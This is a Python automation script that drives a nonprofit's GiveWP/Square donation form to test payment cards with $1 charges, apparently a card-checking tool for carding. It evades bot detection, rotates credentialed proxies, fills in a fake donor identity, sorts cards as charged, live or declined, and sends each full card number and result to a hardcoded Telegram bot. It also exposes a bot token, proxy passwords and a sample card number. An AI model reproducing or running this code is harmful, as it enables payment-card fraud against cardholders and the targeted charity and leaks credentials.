#!/usr/bin/env python3
# ============================================================
#  sq_fast.py — v4 — original working flow + speed tweaks ONLY
# ============================================================

import re, time, json, sys, asyncio
import httpx
from playwright.async_api import async_playwright

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

SQUARE_URL = "https://www.andrewscenter.com/donate/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

FAST_PROXIES = [
    "181.177.75.83:8800:213287:jP3gx6hBPhN",
    "175.29.135.7:5433:5K05CT880J2D:VE1MSDRGFDZB",
    "uk-free-proxy.g-w.info:59782:meetthejack:8ohlsid7hlPenEdsAbQ",
    "175.29.133.8:5433:799JRELTBPAE:F7BQ7D3EQSQA",
    "181.177.72.155:8800:213287:jP3gx6hBPhN",
    "181.177.72.113:8800:213287:jP3gx6hBPhN",
    "154.9.131.106:45378:matwilland:T68DKKgz7c",
    "23.188.208.26:58049:MamunBoss:Update_Verizon",
    "179.61.252.128:21300:bryanmopo45082:LybCY3F32",
    "181.177.75.131:8800:213287:jP3gx6hBPhN",
    "9.236.133.23:45765:valorbotP818i:iTR3ZMI5Efw6",
]

_proxy_idx = 0
_bad_proxies = set()
RETRY_ON_PROXY_FAIL = 3


def log(msg):
    print(f"[SQ] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


def parse_proxy_str(s):
    parts = s.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return {"host": host, "port": port, "user": user, "pw": pw,
                "url": f"http://{user}:{pw}@{host}:{port}"}
    elif len(parts) == 2:
        host, port = parts
        return {"host": host, "port": port, "user": None, "pw": None,
                "url": f"http://{host}:{port}"}
    return None


def to_playwright_proxy(p):
    cfg = {"server": f"http://{p['host']}:{p['port']}"}
    if p.get("user"):
        cfg["username"] = p["user"]
        cfg["password"] = p["pw"]
    return cfg


def next_proxy():
    global _proxy_idx
    for _ in range(len(FAST_PROXIES)):
        s = FAST_PROXIES[_proxy_idx % len(FAST_PROXIES)]
        _proxy_idx += 1
        if s in _bad_proxies:
            continue
        p = parse_proxy_str(s)
        if p:
            return s, p
    _bad_proxies.clear()
    s = FAST_PROXIES[_proxy_idx % len(FAST_PROXIES)]
    _proxy_idx += 1
    return s, parse_proxy_str(s)


def mark_proxy_bad(s):
    if s:
        _bad_proxies.add(s)
        log(f"marked bad: {s.split(':')[0]}:{s.split(':')[1]} (total bad: {len(_bad_proxies)})")


class ProxyFail(Exception):
    pass


async def _wait_frame(page, url_part, timeout_s, poll_ms=150):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for f in page.frames:
            if url_part in (f.url or ""):
                return f
        await page.wait_for_timeout(poll_ms)
    return None


async def _wait_child_frame(frame, name_part, timeout_s, poll_ms=150):
    deadline = time.time() + timeout_s
    np = name_part.lower()
    while time.time() < deadline:
        for f in frame.child_frames:
            n = ((f.name or "") + " " + (f.url or "")).lower()
            if np in n:
                return f
        await frame.wait_for_timeout(poll_ms)
    return None


async def check_square_fast(card_full, debug=False, target_url=SQUARE_URL,
                            proxy_dict=None, tg_updates=True):
    """Original GiveWPSquareChecker flow — speed tweaks only."""
    t_start = time.time()
    timings = {}
    result = {"ok": False, "status": "ERROR", "message": "",
              "card": card_full, "elapsed": 0.0, "timings": timings}

    parts = card_full.replace("/", "|").split("|")
    if len(parts) < 4:
        result["message"] = "invalid card format"
        result["elapsed"] = round(time.time() - t_start, 2)
        return result
    cn, em, ey, cv = (p.strip() for p in parts[:4])
    exp_str = f"{int(em):02d}/{str(ey)[-2:]}"

    first_name, last_name, email = "Brop", "Wafa", "wafabro657@gmail.com"
    address1, address2 = "W23 W 236th Ave", "Kensington Gardens"
    city, state, zip_code = "Schneider", "CA", "90011"
    amount = "1"

    def _t(label, t0, extra=""):
        dt = round(time.time() - t0, 2)
        timings[label] = dt
        line = f"⏱ {label}: {dt}s {extra}".strip()
        log(line)
        if tg_updates and dt > 2:
            asyncio.create_task(tg(line))

    if tg_updates:
        await tg(f"🚀 square check\ncard: {card_full}\nproxy: {proxy_dict['server'] if proxy_dict else 'direct'}")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--window-size=540,1170"],
        )
        try:
            ctx_kwargs = dict(
                user_agent=UA, viewport={"width": 540, "height": 1170},
                locale="en-US", timezone_id="America/New_York",
                device_scale_factor=2, is_mobile=True, has_touch=True,
                ignore_https_errors=True,
            )
            if proxy_dict:
                ctx_kwargs["proxy"] = proxy_dict
            ctx = await browser.new_context(**ctx_kwargs)
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
            """)
            page = await ctx.new_page()

            captured = {"nonce": None}
            response_data = {"checkout_response": None}

            async def on_request(req):
                if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                    try:
                        post = req.post_data
                        if post:
                            m = re.search(r'"(cnon:[^"]+)"', post)
                            if m: captured["nonce"] = m.group(1)
                    except Exception: pass

            async def on_response(resp):
                try:
                    if "givewp-route=donate" in resp.url:
                        response_data["checkout_response"] = await resp.text()
                except Exception: pass

            async def intercept_donate(route):
                request = route.request
                if "givewp-route=donate" in request.url and request.method == "POST":
                    pd = request.post_data or ""
                    mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                    mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                    mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                    mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                    await route.continue_(post_data=mod if mod != pd else pd)
                else:
                    await route.continue_()

            page.on("request", on_request)
            page.on("response", on_response)
            await ctx.route("**/*givewp-route=donate*", intercept_donate)

            # ── goto ── (was: goto + wait 5s + reload + wait 5s)
            t0 = time.time()
            try:
                await page.goto(target_url, wait_until="domcontentloaded", timeout=45_000)
            except Exception as e:
                es = str(e).lower()
                if any(k in es for k in ("proxy", "timeout", "timed out", "net::err",
                                         "connection", "econnrefused", "err_tunnel")):
                    raise ProxyFail(f"goto: {str(e)[:100]}")
                raise
            _t("goto", t0)

            # ── iframe ── (was: 5s+5s wait + 30×500ms polling = 25s)
            t0 = time.time()
            give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 10)
            if not give_frame:
                log("iframe not found — reloading once")
                try:
                    await page.reload(wait_until="domcontentloaded", timeout=45_000)
                except Exception as e:
                    raise ProxyFail(f"reload: {str(e)[:100]}")
                give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 12)
            _t("iframe", t0, extra=f"(found={bool(give_frame)})")
            if not give_frame:
                raise ProxyFail("iframe not found after reload")

            # ── One Time ── (was: 7 selectors × click(5000) + JS fallback + wait 1.5s)
            t0 = time.time()
            one_time_clicked = False
            for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                        'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                        'li:has-text("One Time")', '[data-value="one-time"]',
                        'input[value="one-time"]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click(timeout=2000, force=True)
                        one_time_clicked = True
                        break
                except Exception: continue
            if not one_time_clicked:
                try:
                    await give_frame.evaluate("""() => {
                        for (const el of document.querySelectorAll('*')) {
                            if ((el.innerText || '').trim() === 'One Time' && el.children.length === 0) {
                                el.click(); return true;
                            }
                        }
                        return false;
                    }""")
                except Exception: pass
            _t("one_time", t0)

            # ── amount ── (was: click + fill + type(delay=50) + wait 1.5s)
            t0 = time.time()
            for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.scroll_into_view_if_needed()
                        await loc.click()
                        await loc.fill("")
                        await loc.type(amount, delay=20)
                        break
                except Exception: continue
            _t("amount", t0)

            # ── Donate now ── (was: click(timeout=10000) + wait 15-18s polling for step2)
            t0 = time.time()
            donate_ok = False
            for sel in ['button[type="submit"]:has-text("Donate now")',
                        'button:has-text("Donate now")',
                        'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click(timeout=3000, force=True)
                        donate_ok = True
                        break
                except Exception: continue
            _t("donate_click", t0, extra=f"(ok={donate_ok})")
            if not donate_ok:
                result["message"] = "donate click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── step2 wait ── (was: 18×1000ms polling = 18s)
            t0 = time.time()
            step2_ok = False
            try:
                await give_frame.wait_for_function("""() => {
                    const steps = document.querySelectorAll('.givewp-donation-form__step');
                    for (const s of steps) {
                        if (s.className.includes('--visible') && !s.className.includes('--start')) {
                            if (s.querySelector('input[name="firstName"]')) return true;
                        }
                    }
                    return false;
                }""", timeout=15_000, polling=150)
                step2_ok = True
            except Exception: pass
            _t("step2_wait", t0, extra=f"(ok={step2_ok})")
            if not step2_ok:
                result["message"] = "step2 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── name/email ── (was: click + fill + type(delay=30) per field)
            t0 = time.time()
            for sel, val in [('input[name="firstName"]', first_name),
                             ('input[name="lastName"]', last_name),
                             ('input[name="email"]', email)]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click()
                        await loc.fill("")
                        await loc.type(val, delay=15)
                except Exception: pass
            _t("name_fill", t0)

            # ── Continue ── (was: click(timeout=10000) + 18s polling for step3)
            t0 = time.time()
            cont_ok = False
            for sel in ['button[type="submit"]:has-text("Continue")',
                        'button:has-text("Continue")',
                        'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click(timeout=3000, force=True)
                        cont_ok = True
                        break
                except Exception: continue
            _t("continue_click", t0, extra=f"(ok={cont_ok})")
            if not cont_ok:
                result["message"] = "continue click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── step3 wait ── (was: 18×1000ms polling = 18s)
            t0 = time.time()
            step3_ok = False
            try:
                await give_frame.wait_for_function("""() => {
                    const steps = document.querySelectorAll('.givewp-donation-form__step');
                    for (const s of steps) {
                        if (s.className.includes('--visible')) {
                            if (s.querySelector('input[name="address1"]')) return true;
                        }
                    }
                    return false;
                }""", timeout=15_000, polling=150)
                step3_ok = True
            except Exception: pass
            _t("step3_wait", t0, extra=f"(ok={step3_ok})")
            if not step3_ok:
                result["message"] = "step3 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── address ── (was: select country + wait 2s + 4 fields × (click+fill+type) + state + check square + wait 3s)
            t0 = time.time()
            try:
                await give_frame.select_option('select[name="country"]', "US", timeout=3000)
            except Exception: pass
            # wait for state options to populate
            try:
                await give_frame.wait_for_function("""() => {
                    const s = document.querySelector('select[name="state"]');
                    return s && s.options && s.options.length > 2;
                }""", timeout=4000, polling=150)
            except Exception: pass
            for sel, val in [('input[name="address1"]', address1),
                             ('input[name="address2"]', address2),
                             ('input[name="city"]', city),
                             ('input[name="zip"]', zip_code)]:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click()
                        await loc.fill("")
                        await loc.type(val, delay=15)
                except Exception: pass
            for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                try:
                    s = give_frame.locator(sel).first
                    if await s.count() > 0:
                        await s.select_option(state, timeout=3000)
                        break
                except Exception: continue
            try:
                await give_frame.check('input#square', timeout=3000)
            except Exception: pass
            _t("address_fill", t0)

            # ── card iframe ── (was: 40×500ms polling = 20s)
            t0 = time.time()
            card_frame = await _wait_child_frame(give_frame, "single-card", 10, poll_ms=150)
            _t("card_iframe", t0, extra=f"(found={bool(card_frame)})")
            if not card_frame:
                result["message"] = "card iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── card fields ── (SAME AS ORIGINAL — locator.click + keyboard.type)
            t0 = time.time()

            async def type_card(selectors, value, delay=60):
                for sel in selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await card_frame.wait_for_timeout(100)
                            await page.keyboard.press("Control+A")
                            await page.keyboard.press("Delete")
                            await page.keyboard.type(value, delay=delay)
                            await page.keyboard.press("Tab")
                            return True
                    except Exception: continue
                return False

            ok1 = await type_card(['#cardNumber', 'input[name="cardNumber"]'], cn)
            ok2 = await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
            ok3 = await type_card(['#cvv', 'input[name="cvv"]'], cv)
            log(f"card fill: number={ok1} exp={ok2} cvv={ok3}")

            # ── postal code ──
            for sel in ['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                        'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                        'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]']:
                try:
                    loc = card_frame.locator(sel).first
                    if await loc.count() > 0 and await loc.is_visible():
                        await loc.click()
                        await card_frame.wait_for_timeout(100)
                        await page.keyboard.type(zip_code, delay=60)
                        await page.keyboard.press("Tab")
                        break
                except Exception: continue
            _t("card_type", t0)

            # ── nonce wait ── (was: 20×1000ms polling = 20s)
            t0 = time.time()
            nonce_ok = False
            try:
                await give_frame.wait_for_function("""() => {
                    for (const inp of document.querySelectorAll('input')) {
                        if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return true;
                    }
                    return false;
                }""", timeout=15_000, polling=150)
                nonce_ok = True
                val = await give_frame.evaluate("""() => {
                    for (const inp of document.querySelectorAll('input')) {
                        if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return inp.value;
                    }
                    return null;
                }""")
                if val: captured["nonce"] = val
            except Exception: pass
            _t("nonce_wait", t0, extra=f"(ok={nonce_ok})")
            if not nonce_ok:
                result["message"] = "nonce not generated"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── submit ──
            t0 = time.time()
            submitted = False
            for sel in ['button[type="submit"]:has-text("Donate now")',
                        'button[type="submit"]', 'button:has-text("Donate now")']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click(timeout=3000, force=True)
                        submitted = True
                        break
                except Exception: continue
            _t("submit", t0, extra=f"(ok={submitted})")
            if not submitted:
                result["message"] = "submit failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # ── response wait ── (was: 60×1000ms polling = 60s)
            t0 = time.time()
            deadline = time.time() + 60
            while time.time() < deadline:
                if response_data["checkout_response"]:
                    break
                await asyncio.sleep(0.3)
            _t("response_wait", t0,
               extra=f"(got={'yes' if response_data['checkout_response'] else 'no'})")

            # ── parse ── (SAME AS ORIGINAL)
            if response_data["checkout_response"]:
                try:
                    j = json.loads(response_data["checkout_response"])
                    if j.get("type") == "redirect":
                        rurl = str(j.get("data", {}).get("redirectUrl", ""))
                        if "confirmation-receipt" in rurl:
                            rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                            result.update({"ok": True, "status": "CHARGE",
                                           "message": f"CHARGE 1.00$ (receipt: {rid})",
                                           "redirect_url": rurl})
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": f"redirect: {rurl[:100]}"})
                    else:
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    result.update({"ok": True, "status": "LIVE",
                                                   "message": "INSUFFICIENT_FUNDS",
                                                   "error_code": ic, "detail": msg})
                                else:
                                    result.update({"ok": False, "status": "DECLINED",
                                                   "message": ic, "error_code": ic, "detail": msg})
                                break
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": str(data)[:200] or "unknown"})
                except Exception as e:
                    result.update({"ok": False, "status": "DECLINED",
                                   "message": f"parse error: {e}"})
            else:
                result.update({"ok": False, "status": "DECLINED",
                               "message": "no response captured"})

            result["elapsed"] = round(time.time() - t_start, 2)
            if tg_updates:
                emoji = {"CHARGE": "🔥", "LIVE": "💵", "DECLINED": "❌"}.get(result["status"], "?")
                await tg(f"{emoji} square result\ncard: {card_full}\nstatus: {result['status']}\nmsg: {result['message']}\ntotal: {result['elapsed']}s")
            return result
        finally:
            try: await browser.close()
            except Exception: pass


async def check_with_rotation(card_full, tg_updates=True):
    last = None
    for attempt in range(1, RETRY_ON_PROXY_FAIL + 1):
        pstr, p = next_proxy()
        log(f"attempt {attempt}/{RETRY_ON_PROXY_FAIL} — proxy {pstr.split(':')[0]}:{pstr.split(':')[1]}")
        if tg_updates:
            await tg(f"🌐 attempt {attempt} proxy {pstr.split(':')[0]}:{pstr.split(':')[1]}")
        try:
            res = await check_square_fast(card_full, proxy_dict=to_playwright_proxy(p),
                                          tg_updates=tg_updates)
            return res
        except ProxyFail as e:
            log(f"proxy fail: {e}")
            mark_proxy_bad(pstr)
            last = {"ok": False, "status": "ERROR", "message": f"proxy fail: {str(e)[:100]}",
                    "card": card_full, "elapsed": 0.0, "timings": {}}
            continue
        except Exception as e:
            log(f"attempt {attempt} exc: {type(e).__name__}: {e}")
            last = {"ok": False, "status": "ERROR", "message": f"{type(e).__name__}: {str(e)[:100]}",
                    "card": card_full, "elapsed": 0.0, "timings": {}}
            continue
    return last or {"ok": False, "status": "ERROR", "message": "all attempts failed",
                    "card": card_full, "elapsed": 0.0, "timings": {}}


async def main():
    card = sys.argv[1] if len(sys.argv) > 1 else "5144010841785079|07|2029|345"
    res = await check_with_rotation(card, tg_updates=True)
    print(f"\n[RESULT] {res['status']} | {res['message']} | {res['elapsed']}s", flush=True)
    print("[TIMINGS]:", flush=True)
    for k, v in sorted(res["timings"].items(), key=lambda x: -x[1]):
        print(f"   {k}: {v}s", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
